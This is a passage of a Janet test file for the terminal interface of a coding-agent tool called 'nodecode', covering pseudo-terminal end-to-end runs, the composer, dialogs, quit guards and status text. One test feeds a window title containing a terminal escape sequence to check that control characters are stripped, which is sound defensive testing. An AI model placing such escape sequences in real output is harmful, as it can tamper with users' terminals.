      (let [seen (try (string (slurp stty-seen)) ([_] ""))]
        (check (and (peg/find '(* (set " \n") "icanon") seen) (peg/find '(* (set " \n") "echo") seen))
               "the editor gets a cooked terminal: raw mode left"))
      (check (and res (res "answer")) "the mock's answer renders, its markdown painted")
      (check (and res (res "completed")) "the turn completes in the composer status")
      (check (and res (res "exited")) "ctrl+q leaves")
      (check (and res (res "dropdown")) "/se drops the matching commands under the composer")
      (check (and res (res "sheet")) "/cells opens its sheet")
      (check (and res (res "sheet_closed")) "Esc closes the sheet")
      (check (and res (res "drag_copied")) "a drag across the answer marks it and the release copies")
      (check (and res (res "select_mode")) "ctrl+y opens the keyboard selection")
      (check (and res (res "select_copied")) "v $ y marks the line and copies it")
      (check (and res (res "select_closed")) "the copy leaves the selection")
      (check (and res (res "long_answer")) "a long answer streams in")
      (check (and res (res "pinned")) "its prompt stays pinned over the words under it")
      (check (and res (res "image_band")) "the picture it names is drawn in its band (kitty)")
      (check (and res (res "pasted")) "a pasted image file's path stages [Image #1]")
      (check (and res (res "pasted_sent")) "the prompt carrying it runs")
      (check (some (fn [req] (string/find "\"image\"" (string (req :body)))) (mk :requests))
             "the pasted picture reaches the provider as image content")
      (when (and res (not (and (res "answer") (res "footer") (res "sheet") (res "pinned") (res "pasted")))) (eprint (res "first") "\n----\n" (res "screen")))
      (try (os/execute [;(bin) "gateway" "stop"] :pe (merge (os/environ) {"NODECODE_HOME" tui-home})) ([_] nil))
      ((mk :close)))))

(deftest "e2e: nodecode setup walks a scratch home through a pseudo-terminal"
  (cond
    (not-on-windows "the pseudo-terminal end to end"
                    "python3's pty module drives a POSIX pseudo-terminal; Windows' console is ConPTY, which it cannot drive")
    nil
    (not (util/which "python3"))
    (check false "python3 drives the pseudo-terminal")
    (let [setup-home (util/path-join home "pty-setup")
          account (util/path-join setup-home "account")
          mk (mock/start @[])
          script (util/path-join home "drive.py")]
      (util/mkdirp account)
      (write-config setup-home {"providers" {"loop" {"sdk" "anthropic" "base_url" (mk :url) "models" ["m0" "m1"]}}})
      (spit script driver)
      (def r (util/run ["python3" script ;(bin) "setup"]
                       :env (merge (os/environ) {"NODECODE_HOME" setup-home "HOME" account "NODECODE_MODELS_CATALOG_URL" ""
                                                 "TERM" "xterm-256color" "NODECODE_LINE_SHELL" "0" "DRIVE_MODE" "setup"})))
      (def res (try (json/decode (last (filter |(string/has-prefix? "{" $) (util/lines (r :out))))) ([_] nil)))
      (unless res (eprint (r :out) (r :err)))
      (check (and res (res "walk")) "the walk opens on step one")
      (check (and res (res "model")) "a provider on this machine goes on to the model")
      (check (and res (res "listed")) "its models are listed")
      (check (and res (res "effort")) "then the effort")
      (check (and res (res "ready")) "the last page")
      (check (and res (res "named")) "it names the model picked")
      (check (and res (res "closed")) "Start closes the walk")
      (check (and res (res "exited")) "ctrl+q leaves")
      (when (and res (not (res "ready"))) (eprint (res "first") "\n----\n" (res "screen")))
      (def cfg (json/decode (json/strip-jsonc (slurp (util/path-join setup-home "config.jsonc")))))
      (check (deep= {"provider" "loop" "model" "m0"}
                    (let [dm (get-in cfg ["general" "default_model"])] (and dm {"provider" (dm "provider") "model" (dm "model")})))
             "the default model is saved")
      (def r2 (util/run [;(bin) "setup"] :env (merge (os/environ) {"NODECODE_HOME" setup-home})))
      (check (= 2 (r2 :code)) "with no terminal, exit 2")
      (check (string/find "nodecode setup needs a terminal (no controlling tty); run it in one." (r2 :err)) "and say why")
      (try (os/execute [;(bin) "gateway" "stop"] :pe (merge (os/environ) {"NODECODE_HOME" setup-home})) ([_] nil))
      ((mk :close)))))


(def resume-driver ``
import pty, os, sys, select, time, re, json, fcntl, termios, struct
pid, fd = pty.fork()
if pid == 0:
    os.execvp(sys.argv[2], sys.argv[2:])
fcntl.ioctl(fd, termios.TIOCSWINSZ, struct.pack('HHHH', 30, 100, 0, 0))
want = sys.argv[1]
out = b''
seen = False
end = time.time() + 30
while time.time() < end:
    r, _, _ = select.select([fd], [], [], 0.05)
    if r:
        try: d = os.read(fd, 65536)
        except OSError: break
        if not d: break
        out += d
        if b'a=q' in d: os.write(fd, b'\x1b_Gi=1;OK\x1b\\')
        if b'\x1b[16t' in d: os.write(fd, b'\x1b[6;20;10t')
        if b'\x1b[c' in d: os.write(fd, b'\x1b[?62;4c')
        text = re.sub(r'\x1b\[[0-9;?<>=]*[ -/]*[@-~]', '', out.decode('utf-8', 'replace'))
        if want in text: seen = True; break
time.sleep(0.3)
os.write(fd, b'\x11')
t = time.time() + 5
while time.time() < t:
    r, _, _ = select.select([fd], [], [], 0.05)
    if r:
        try:
            if not os.read(fd, 65536): break
        except OSError: break
print(json.dumps({"seen": seen}))
``)

(deftest "e2e: a bare resume, or a session that is not there, opens the session picker"
  (cond
    (not-on-windows "the pseudo-terminal end to end"
                    "python3's pty module drives a POSIX pseudo-terminal; Windows' console is ConPTY, which it cannot drive")
    nil
    (not (util/which "python3"))
    (check false "python3 drives the pseudo-terminal")
    (let [rhome (util/path-join home "pty-resume")
          mk (mock/start @[{:text "the piped answer"}])
          script (util/path-join home "resume.py")]
      (util/mkdirp rhome)
      (mock-config rhome (mk :url))
      (spit script resume-driver)
      (def env (merge (os/environ) {"NODECODE_HOME" rhome "NODECODE_MODELS_CATALOG_URL" "" "TERM" "xterm-256color"
                                    "NODECODE_LINE_SHELL" "0" "XDG_CACHE_HOME" (util/path-join rhome "cache")}))
      (defn drive [want & words]
        (def r (util/run ["python3" script want ;(bin) ;words] :env env))
        (def res (try (json/decode (last (filter |(string/has-prefix? "{" $) (util/lines (r :out))))) ([_] nil)))
        (and res (res "seen")))
      (check (drive "No session s-nope in this home" "resume" "s-nope") "a session that is not there: the picker says so")
      (check (drive "Type to search sessions" "resume") "bare: the picker opens")
      # The line shell on a terminal, stdin a pipe: the piped text leads the
      # first prompt, and the shell reads its lines from the terminal.
      (def r (util/run ["python3" script "the piped answer" "sh" "-c"
                        (string "echo piped words | " (string/join (bin) " ") " -- after")]
                       :env (merge env {"NODECODE_LINE_SHELL" "1"})))
      (check (string/find "\"seen\": true" (r :out)) (r :out))
      (def asked (string/join (map |(string ($ :body)) (mk :requests))))
      (check (string/find "piped words\\n\\nafter" asked) asked)
      (try (os/execute [;(bin) "gateway" "stop"] :pe env) ([_] nil))
      ((mk :close)))))

(deftest "side tables keyed by a row survive a collection while an equal row is shown"
  # upstream hangs them on the row object (eq, weak); a Janet table compares
  # strings by value and keeps the first key object it was given, so an
  # equal row laid out again later lost its entry once that first one was
  # collected.  Rows are interned: equal rows are one string.
  (def call @{:tool-call-id "c-side" :tool-name "sh"})
  (defn laid [] (lay/lline-rows (lay/lline :text "running the long build" :role :prose :ember call
                                           :aside (lay/seg :text "9:41 AM" :tone :muted)) 60))
  (var first-rows (laid))
  (def [painted plains] (laid))
  (set first-rows nil)
  (repeat 4 (gccollect))
  (check (= call (lay/ember-line (first painted))) "the ember still finds the shown row")
  (def before (length (pairs lay/ember-line)))
  (each i (range 50) (lay/lline-rows (lay/lline :text (string "gone " i) :role :prose :ember call) 60))
  (repeat 4 (gccollect))
  (check (<= (length (pairs lay/ember-line)) (+ before 2)) "rows no line shows any more let their entries go")
  # a block's composed rows key fade-line (note-row-fades): the same holds
  (defn block-row [] (((lay/row-display-block @{:kind :text :role "assistant" :text "a fading answer"
                                                :retention :live-only} :width 60) :lines) 0))
  (def fade @{:fade "sentinel"})
  (var old-row (block-row))
  (put lay/fade-line old-row [fade :item])
  (def shown (block-row))
  (set old-row nil)
  (repeat 4 (gccollect))
  (check (= fade (get-in lay/fade-line [shown 0])) "a fade marked on an equal block row is found on the shown one")
  # the sentinel is no fade: leave no row marked with it for later frames
  (put lay/fade-line shown nil))

(deftest "view: the window title carries the session's state"
  (def model (m/make-model :session-id "s-1"))
  (put model :session-title "fix the parser")
  (check (= "fix the parser · nodecode" (view/shell-window-title model)) "idle: the session, then nodecode")
  (put model :session-title nil)
  (check (= "nodecode" (view/shell-window-title model)) "no session title: just nodecode")
  (put model :session-title "fix the parser")
  (put model :turn-in-flight "t-1")
  (put model :turn-started-at (os/clock :monotonic))
  (paint/note-turn-activity model "thinking" :thinking)
  (def glyph (paint/live-mark model))
  (check (and glyph (index-of glyph (theme/status-marks :thinking))) "the live bar's mark is the running verb's frame")
  (check (= (string glyph " fix the parser · nodecode") (view/shell-window-title model)) "working: the live bar's mark in front")
  (put model :questions @[@{"question_id" "q1"}])
  (check (= "! fix the parser · nodecode" (view/shell-window-title model)) "an open question outranks the turn: `!' in front")
  (put model :turn-in-flight nil)
  (check (= "! fix the parser · nodecode" (view/shell-window-title model)) "and waits on the user while idle too")
  (put model :questions @[])
  (check (= "fix the parser · nodecode" (view/shell-window-title model)) "answered and done: idle again")
  (check (= "fix the parser]0;x · nodecode" (view/compose-window-title "fix the parser\e]0;x\x07" :idle))
         "C0 controls are dropped, so a title carries no escape of its own")
  (check (= "abcd · nodecode" (view/compose-window-title "ab\x7fc\xc2\x9bd" :idle)) "DEL and C1 are dropped too")
  (check (= "! nodecode" (view/compose-window-title "\e\a" :waiting)) "a title of controls alone is blank"))

(deftest "esc with the slash menu open in a turn closes the menu, never stops the turn"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 80 24))
  (put model :turn-in-flight "t-1")
  (editor/insert (model :editor) "/")
  (check (composer/composer-suggestions model) "the menu is open")
  (frame/update model (msg/key :escape))
  (check (not (model :stopping)) "the turn runs on")
  (check (nil? (composer/composer-suggestions model)) "the menu closed")
  (frame/update model (msg/key :escape))
  (check (model :stopping) "a second Esc stops the turn"))

(deftest "a prompt submitted while disconnected is kept, and said"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 80 24))
  (put model :disconnected true)
  (editor/insert (model :editor) "hello there")
  (def [_ cmd] (frame/update model (msg/key :enter)))
  (check (nil? cmd) "nothing is sent")
  (check (= "hello there" (editor/value (model :editor))) "the draft stays")
  (check (string/has-prefix? "Not connected" (get-in model [:composer-status :text])) "and the status says why"))

(deftest "a backgrounded eval's exit closes its card in the history, and its wake is a notice"
  (def state (ig/make-state))
  (ig/ingest-tool-call-fact state "call-1" "eval" "{}" :turn-id "t1")
  (ig/ingest-tool-result-fact state "call-1" "eval" "started" :turn-id "t1"
                              :metadata {"background_shell" {"status" "running"}})
  # The turn ends and its rows go into the history.
  (array/concat (state :history-rows) (state :tail-rows))
  (array/clear (state :tail-rows))
  (ig/ingest-tool-result-fact state "call-1" "eval" "" :turn-id "t1"
                              :metadata {"background_shell" {"status" "exited" "exit_code" 0 "tail" "done"}})
  (def cards (filter |(= :tool-call ($ :kind)) (ig/transcript-rows state)))
  (check (= 1 (length cards)) (string (length cards) " cards"))
  (check (= "complete" ((first cards) :tool-status)) "the card is no longer waiting")
  (ig/apply-event state (ev "turn.input_committed" {"kind" "wake" "disposition" "started" "role" "user"
                                                    "message" "[eval 2 exited: exited]\n"} "t2"))
  (def last-row (last (ig/transcript-rows state)))
  (check (= :system-notice (last-row :kind)) "the wake is no user prompt")
  (check (= "woke: exec 2 finished" (last-row :text)) (last-row :text)))

(deftest "a wake whose input does not name it turns into a notice once its turn starts"
  (def state (ig/make-state))
  (ig/apply-event state (ev "turn.input_committed" {"disposition" "started" "role" "user" "prompt-id" "t9"
                                                    "message" "[eval 3 exited: exited]\nfinished"} "t9"))
  (ig/apply-event state (ev "turn.started" {"kind" "wake" "input" "[eval 3 exited: exited]\nfinished"} "t9"))
  (def rows (ig/transcript-rows state))
  (check (not (find |(and (= :text ($ :kind)) (= "user" ($ :role))) rows)) "no user prompt left")
  (check (find |(= "woke: exec 3 finished" ($ :text)) rows) "the notice in its place"))

(deftest "a backgrounded eval that printed nothing closes its card with what it ran to"
  (def state (ig/make-state))
  (ig/ingest-tool-call-fact state "call-9" "eval" "{}" :turn-id "t1")
  (ig/ingest-tool-result-fact state "call-9" "eval" "{\"status\":\"running\"}" :turn-id "t1"
                              :metadata {"background_shell" {"status" "running"}})
  (ig/ingest-tool-result-fact state "call-9" "eval" "" :turn-id "t1"
                              :metadata {"background_shell" {"status" "exited" "exit_code" 0 "result" "finished"}})
  (def card (find |(= :tool-call ($ :kind)) (ig/transcript-rows state)))
  (check (= "finished" (card :text)) (card :text)))

(deftest "ctrl+q and ctrl+d never quit over a dialog or a draft at one press"
  (var now 100)
  (exit-guard/set-clock! (fn [] now))
  (defn quits? [cmd] (and (function? cmd) (msg/is? (cmd) :quit)))
  (defn key [model c] ((frame/update model (msg/key c :mod msg/mod-ctrl)) 1))
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 80 24))
  (def ed (model :editor))
  (editor/insert ed "two\nlines")
  (check (not (quits? (key model "q"))) "ctrl+q over a draft arms")
  (check (string/find "ctrl+q again" (get-in model [:composer-status :text] "")) (get-in model [:composer-status :text]))
  (check (composer/composer-status-lines model 80) "the hint shows under the draft, not only over an empty composer")
  (check (= "two\nlines" (editor/value ed)) "the draft stays")
  (+= now 0.5)
  (check (quits? (key model "q")) "a second press quits")
  (editor/reset ed)
  (editor/insert ed "abc")
  (editor/handle-key ed (msg/key :home))
  (check (not (quits? (key model "d"))) "ctrl+d over a draft never quits")
  (put model :exit-armed-at nil)
  (editor/reset ed)
  (dialog/open-picker-dialog model "Some" [(dialog/picker-row :label "a" :value 1)] (fn [m v] nil))
  (check (not (quits? (key model "d"))) "ctrl+d in a dialog does not quit")
  (check (nil? (dialog/current model)) "it closes the dialog, as Esc")
  (+= now 5)
  (check (quits? (key model "d")) "on an empty composer with nothing open, ctrl+d quits")
  (+= now 5)
  (put model :exit-armed-at nil)
  (put model :turn-in-flight "t-run")
  (check (not (quits? (key model "d"))) "with a turn running, ctrl+d asks first")
  (check (string/find "A turn is running" (get-in model [:composer-status :text] "")) (get-in model [:composer-status :text]))
  (+= now 0.5)
  (check (quits? (key model "d")) "and a second press quits")
  (put model :turn-in-flight nil)
  (exit-guard/set-clock! nil))

(deftest "editor: Backspace and Delete take a paste's marker whole"
  (def e (ed-make "see [Paste #1] ok"))
  (put e :row 0) (put e :col 15)
  (ed-key e :backspace)
  (check (= "see ok" (editor/value e)) (editor/value e))
  (check (= 4 (e :col)) "the caret where the marker began")
  (def f (ed-make "x [Paste #3]"))
  (put f :row 0) (put f :col 2)
  (ed-key f :delete)
  (check (= "x " (editor/value f)) (editor/value f))
  (def g (ed-make "plain"))
  (put g :col 5)
  (ed-key g :backspace)
  (check (= "plai" (editor/value g)) "other text a character at a time"))

(deftest "a short window still marks its prompt and keeps its footer"
  (def model (m/make-model :session-id "s"))
  (frame/update model (msg/window-size 60 10))
  (editor/insert (model :editor) "hi")
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (def at (find-index |(string/has-prefix? "   > hi" $) rows))
  (check at (string "the one-row composer has its >, in line with the header and footer: " (string/format "%q" rows)))
  (def under (get rows (inc at) ""))
  (check (not (empty? (string/trim under))) (string "and a footer under it: " (string/format "%q" rows))))

(deftest "composer: the prompt's > marks the draft's first line, never a line scrolled to the top"
  (def model (m/make-model :session-id "s"))
  (frame/update model (msg/window-size 80 24))
  (editor/insert (model :editor) (string/join (seq [i :range [0 14]] (string "draft line " i)) "\n"))
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (def above (find-index |(string/find "↑" $) rows))
  (check above (string/format "the draft scrolls, the rows above counted in its first row's indent: %q" rows))
  (check (and above (not (string/find "> draft" (rows above)))) (string "no > on " (get rows above)))
  (put (model :editor) :row 0) (put (model :editor) :col 0)
  (def top (map mouse/plain-frame-row (frame/compose-frame model)))
  (check (find |(string/find "> draft line 0" $) top) "at the top, the first line carries it"))

(deftest "composer: a draft one line past the cap shows that line, not a +1 line marker in its row"
  (def model (m/make-model :session-id "s"))
  (frame/update model (msg/window-size 60 14))
  (editor/insert (model :editor) "line one\nline two\nline three\nline four\nline five")
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (check (not (find |(string/find "+1 line" $) rows)) (string/format "no marker: %q" rows))
  (def at (find-index |(string/find "> line one" $) rows))
  (check at (string/format "the first line shows, with its >: %q" rows))
  (check (and at (string/find "line five" (get rows (+ at 4) ""))) (string/format "and all five in a row: %q" rows))
  (put (model :editor) :row 0) (put (model :editor) :col 0)
  (def top (map mouse/plain-frame-row (frame/compose-frame model)))
  (check (not (find |(string/find "+1 line" $) top)) (string/format "with the caret on top, no marker below: %q" top))
  (def at2 (find-index |(string/find "> line one" $) top))
  (check (and at2 (string/find "line five" (get top (+ at2 4) ""))) (string/format "the last line shows: %q" top))
  (check (= (length rows) (length top)) "the frame keeps its height")
  (editor/insert (model :editor) "line zero\n")
  (def two (map mouse/plain-frame-row (frame/compose-frame model)))
  (def at3 (find-index |(string/find "> line zero" $) two))
  (check (and at3 (string/find "line five" (get two (+ at3 5) ""))) (string/format "two hidden lines: both pad rows show them: %q" two))
  (check (not (find |(string/find "↓" $) two)) (string/format "nothing left to count: %q" two))
  (editor/insert (model :editor) "line minus one\n")
  (def three (map mouse/plain-frame-row (frame/compose-frame model)))
  (check (find |(string/has-suffix? "↓1" (string/trimr $)) three) (string/format "three hidden lines: two shown in the pad rows, one counted: %q" three)))

(deftest "editor: a paste's marker is one glyph to the arrows, the word keys and typing"
  (def e (ed-make "see [Paste #1] ok"))
  (put e :row 0) (put e :col 15)
  (ed-key e :left)
  (check (= 4 (e :col)) (string "Left steps over the marker: " (e :col)))
  (ed-key e :right)
  (check (= 15 (e :col)) (string "Right too: " (e :col)))
  (put e :col 8)
  (editor/insert e "Q")
  (check (= "see [Paste #1] Qok" (editor/value e)) (string "typing inside lands after it: " (editor/value e)))
  (def w (ed-make "see [Paste #2] "))
  (put w :col 15)
  (editor/word w -1 true)
  (check (= "see " (editor/value w)) (string "a word delete takes it whole: " (editor/value w))))

(deftest "a step opened from a list: Esc and Stay go back to the list, on its row; the footer says back"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 80 24))
  (defn screen [] (string/join (map mouse/plain-frame-row (frame/compose-frame model)) "\n"))
  (defn press [code] (frame/update model (msg/key code)))
  (var parent nil)
  (defn open-parent []
    (set parent (dialog/open-picker-dialog
                  model "Things" [(dialog/picker-row :label "First" :value 1) (dialog/picker-row :label "Second" :value 2)]
                  (fn [model v]
                    (dialog/come-back-to model parent)
                    (dialog/open-picker-dialog
                      model "Sure?" [(dialog/picker-row :label "Stay" :value false) (dialog/picker-row :label "Go" :value true)]
                      (fn [model yes] (unless yes (dialog/back-to model parent)) nil))
                    nil)
                  :enter-keeps true)))
  (open-parent)
  (press :down)
  (press :enter)
  (check (= "Sure?" ((dialog/current model) :title)) "the step opens")
  (check (string/find "esc  back" (screen)) (screen))
  (press :escape)
  (check (= parent (dialog/current model)) "Esc seats the list again")
  (check (= 1 (parent :selection)) "on the row it was on")
  (check (string/find "esc  close" (screen)) "the list itself closes")
  (press :enter)
  (press :enter)
  (check (= parent (dialog/current model)) "Stay seats the list again")
  (press :escape)
  (check (nil? (dialog/current model)) "Esc on the list then closes it, not back into the list"))

(deftest "editor: the rows out of view count as wrapped, a long line by what it hides"
  (def e (editor/make-editor :width 20 :max-height 3))
  (editor/insert e (string/join (seq [i :range [0 60]] (string/format "w%03d" i)) " "))
  (def [above below] (editor/hidden-lines e))
  (check (> above 5) (string "one long line hides many rows above, not 1: " above))
  (check (= 0 below) "the caret's row at the bottom")
  (editor/insert e "\nlast")
  (check (= (inc above) (first (editor/hidden-lines e))) "a new row pushes one more out of view"))

(deftest "a status said under an earlier key leaves a dialog's keys; one said for it shows"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 80 24))
  (defn screen [] (string/join (map mouse/plain-frame-row (frame/compose-frame model)) "\n"))
  (composer/show-status model "No question is waiting for an answer")
  (frame/update model (msg/key :f12))
  (dialog/open-picker-dialog model "Pick" [(dialog/picker-row :label "One" :value 1)] (fn [m v] nil))
  (check (string/find "esc  close" (screen)) "the keys show")
  (check (not (string/find "No question is waiting" (screen))) "not the earlier notice")
  (composer/show-status model "Saved")
  (check (string/find "Saved" (screen)) "a notice said for it takes the row a while"))

(deftest "a search that matches nothing says so in one wording, naming the words"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 80 24))
  (defn screen [] (string/join (map mouse/plain-frame-row (frame/compose-frame model)) "\n"))
  (dialog/open-picker-dialog model "Pick" [(dialog/picker-row :label "One" :value 1)] (fn [m v] nil) :searchable true)
  (each c "zzq" (frame/update model (msg/key (string/from-bytes c) :text (string/from-bytes c))))
  (check (string/find "Nothing matches “zzq”" (screen)) (screen)))

(deftest "the composer's view hint is a link to the view it names; a backgrounded run reads running"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 100 30))
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (def y (model :composer-links-y))
  (check y "the hint's row is known")
  (def row (rows y))
  (def x (string/find "developer view" row))
  (check x row)
  (check (deep= [:command "details developer"] (mouse/footer-link-at model (+ x 2) (inc y))) "a click on it names the view")
  (check (nil? (mouse/footer-link-at model 1 (inc y))) "the text left of it is no link")
  (def state (ig/make-state))
  (ig/ingest-tool-call-fact state "call-1" "eval" {"code" "(sh \"sleep 9\")"} :turn-id "t1")
  (ig/ingest-tool-result-fact state "call-1" "eval" "Started." :turn-id "t1"
                              :metadata {"background_shell" {"status" "running"}})
  (def card (find |(= :tool-call ($ :kind)) (ig/transcript-rows state)))
  (check (= "background" (card :tool-status)) (card :tool-status))
  (check (= "Waiting 9s…" (lay/group-title @{:members @[card]})) (lay/group-title @{:members @[card]})))

(deftest "while a search is typed, the footer says Esc clears it"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 80 24))
  (defn screen [] (string/join (map mouse/plain-frame-row (frame/compose-frame model)) "\n"))
  (dialog/open-picker-dialog model "Pick" [(dialog/picker-row :label "One" :value 1)] (fn [m v] nil) :searchable true)
  (check (string/find "esc  close" (screen)) "no search: Esc closes")
  (frame/update model (msg/key "z" :text "z"))
  (check (string/find "esc  clear search" (screen)) (screen)))

(deftest "a narrow tab row keeps every tab; the context gives way"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 60 16))
  (defn screen [] (string/join (map mouse/plain-frame-row (frame/compose-frame model)) "\n"))
  (dialog/open-picker-dialog model "Usage" [(dialog/picker-row :label "One" :value 1)] (fn [m v] nil)
                             :context "every session over the whole of time"
                             :tabs [{:label "Today"} {:label "7 days"} {:label "30 days"} {:label "All"}])
  (check (string/find "All" (screen)) (screen))
  (check (not (string/find "whole of time" (screen))) "the context is what goes"))

(deftest "standard view: words said between a turn's calls ride in its run, not dropped"
  (def a @{:kind :text :role "assistant" :turn-id "t1" :text "It's running; I'll tell you."})
  (def call @{:kind :tool-call :turn-id "t1" :tool-name "eval" :tool-status "complete"})
  (def b @{:kind :text :role "assistant" :turn-id "t1" :text "It finished."})
  (def items (lay/group-rows @[a call b]))
  (def run (find |($ :group) items))
  (check (index-of a (run :members)) "the earlier words are in the run")
  (check (index-of b items) "the newest stand after it")
  (check (not (index-of a items)) "not twice"))

(deftest "a lost gateway is said plainly, then its return"
  (def model (m/make-model :session-id "s-lost"))
  (frame/update model (msg/window-size 100 30))
  (frame/update model @{:type :gateway-lost})
  (check (= "Lost the connection to the gateway · reconnecting…" (get-in model [:composer-status :text])) "lost: in words the operator uses")
  (check (model :disconnected)))

(deftest "a run is titled by what its commands did, else by how many ran"
  (def state (ig/make-state))
  (defn call [id code &opt files]
    (ig/ingest-tool-call-fact state id "eval" {"code" code} :turn-id "t1")
    (ig/ingest-tool-result-fact state id "eval" "ok" :turn-id "t1"
                                :metadata (if files {"workspace_diff" {"files" (map |{"path" $ "added" 1 "removed" 0} files)}} {}))
    (find |(and (= :tool-call ($ :kind)) (= id ($ :tool-call-id))) (ig/transcript-rows state)))
  (def read (call "c1" "(sh \"cat calc.py\")"))
  (def edit (call "c2" "(edit \"calc.py\" \"a\" \"b\")" ["calc.py"]))
  (def script (call "c3" "(sh \"python3 calc.py\")"))
  (check (= "Edited 1 file" (lay/group-title @{:members @[edit]})) (lay/group-title @{:members @[edit]}))
  (check (= "Read 1 file, edited 1 file" (lay/group-title @{:members @[read edit]})) (lay/group-title @{:members @[read edit]}))
  (check (= "Ran 3 commands" (lay/group-title @{:members @[read edit script]})) "a command no family names: counted as commands")
  (ig/ingest-tool-call-fact state "c9" "eval" {"code" "(write \"new.py\" \"x\")"} :turn-id "t1")
  (ig/ingest-tool-result-fact state "c9" "eval" "ok" :turn-id "t1"
                              :metadata {"workspace_diff" {"files" [{"path" "new.py" "added" 1 "removed" 0 "patch" "new file mode 100644\n"}]}})
  (def made (find |(and (= :tool-call ($ :kind)) (= "c9" ($ :tool-call-id))) (ig/transcript-rows state)))
  (def made-title (lay/group-title @{:members @[made]}))
  (check (not (string/find "dited" made-title)) (string "a run that only made a file does not say edited: " made-title))
  (def wait (call "c4" "(sh \"sleep 20\")"))
  (put wait :tool-status "stopped")
  (check (= "Waiting 20s · stopped" (lay/group-title @{:members @[wait]})) (lay/group-title @{:members @[wait]}))
  # The arguments as the gateway hands them: a JSON text.
  (put wait :tool-args "{\"code\": \"(sh \\\"sleep 20\\\")\"}")
  (def [_ _ _ words] (lay/call-line-parts wait))
  (check (= "Waiting 20s" words) (string "its own line says what it was doing, not the snippet's syntax: " words))
  # A created file says so, in the call's words and the run's.
  (def made (call "c5" "(write-file \"new.py\" ($ \"t\"))" ["new.py"]))
  (put made :metadata @{"workspace_diff" @{"files" @[@{"path" "new.py" "added" 1 "removed" 0
                                                       "patch" "diff --git a/new.py b/new.py\nnew file mode 100644\n--- /dev/null\n+++ b/new.py\n@@ -0,0 +1 @@\n+print(1)\n"}]}})
  (check (= "Created new.py" (lay/tool-summary-words made)) (string (lay/tool-summary-words made))))

(deftest "a turn done with an exec still running in the background says so"
  (def model (m/make-model :session-id "s-bg"))
  (frame/update model (msg/window-size 100 30))
  (put model :turn-in-flight "t1")
  (put-in model [:state :background-rows] @[@{:status :running}])
  (frame/fold-event model @{"type" "turn.completed" "payload" @{} "metadata" @{"turn_id" "t1" "occurred_at" "2026-12-11T00:00:00Z"}})
  (check (= "Completed · 1 exec still running in the background" (get-in model [:composer-status :text]))
         (get-in model [:composer-status :text])))

(deftest "a reply cut short, or empty, says so under it and in the composer; a whole one is Completed"
  (defn turn-of [w h blocks stop &opt tokens]
    (def model (m/make-model :session-id "s-cut"))
    (frame/update model (msg/window-size w h))
    (def text (string/join (map |($ "text") blocks)))
    (each [kind payload]
      [["turn.started" @{}]
       ["turn.input_committed" @{"role" "user" "message" "a story" "disposition" "started"}]
       ["turn.assistant_message_completed"
        @{"role" "assistant" "message" @{"role" "assistant" "content" text} "blocks" blocks "stop_reason" stop "output_tokens" tokens}]
       ["turn.usage" @{"input-tokens" 5000 "output-tokens" (or tokens 9)}]
       ["turn.completed" @{"rounds" 1}]]
      (frame/fold-event model @{"type" kind "payload" payload
                                "metadata" @{"turn_id" "t1" "occurred_at" "2026-12-11T00:00:00Z"}}))
    [(get-in model [:composer-status :text])
     (string/join (map |(string/trim $) (map mouse/plain-frame-row (frame/compose-frame model))) " ")])
  (def half @[@{"type" "text" "text" "She climbed the sp"}])
  (each [w h] [[90 36] [30 10]]
    (def size (string w "x" h ": "))
    (def [status screen] (turn-of w h half "max_tokens" 1080))
    (check (= "Cut off at the output limit (1,080 tokens): ask it to continue" status) (string size status))
    (when (= h 36) (check (string/find "She climbed the sp" screen) (string size screen)))
    (check (string/find "■ Cut off at the" screen) (string size "the transcript says so too: " screen))
    (def [status screen] (turn-of w h half "content_filter"))
    (check (= "Stopped by the provider's content filter" status) (string size status))
    (def [status screen] (turn-of w h half "end_turn" 80))
    (check (= "Completed" status) (string size status))
    (check (not (string/find "Cut off" screen)) (string size screen))
    (def [status screen] (turn-of w h @[] "end_turn"))
    (check (= "The model sent an empty reply" status) (string size status))))

(deftest "frame: the landing screen shows on a narrow window, and the footer keeps the model's name"
  (def model (m/make-model :session-id "s-1"))
  (put model :target @{"provider" "anthropic" "model" "claude-sonnet-5-5" "effort" "medium"})
  (frame/update model (msg/window-size 40 14))
  (frame/update model (msg/tick))
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (check (find |(string/find "Tip " $) rows) (string "the tip at 40 columns:\n" (string/join rows "\n")))
  (frame/update model (msg/window-size 36 16))
  (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
  (check (find |(string/find "claude-sonnet-5-5 (medium)" $) rows) (string "the model whole, the provider's word gone:\n" (string/join rows "\n"))))

(deftest "frame: the footer and the status line under it drop whole parts, never cut a word"
  (each w [36 40 44 48 50 54 58 62 70 80]
    (def model (m/make-model :session-id "s-1"))
    (put model :target @{"provider" "anthropic" "model" "claude-sonnet-5-5" "effort" "medium"})
    (frame/update model (msg/window-size w 24))
    (frame/update model (msg/tick))
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (def status (find |(string/find "▸ 0" $) rows))
    (check status (string "the status line shows at " w))
    (check (and status (not (string/find "…" status))) (string "it is never cut at " w ": " status))
    (check (and status (not (string/find "queueds" status))) (string "a short word is not made plural at " w ": " status))
    (def footer (find |(string/find "claude-sonnet-5-5" $) rows))
    (check footer (string "the footer names the model at " w))
    (check (and footer (not (peg/find '(* "…" (+ " " -1)) footer))) (string "the footer's left is never cut at " w ": " footer))))

(deftest "a stopped turn says Stopped: past tense under the armed guard, plainly after Esc"
  (var now 100)
  (exit-guard/set-clock! (fn [] now))
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 80 24))
  (defn cancelled [] (frame/fold-event model @{"type" "turn.cancelled" "payload" @{} "metadata" @{"turn_id" "t-1" "occurred_at" "2026-12-11T00:00:00Z"}}))
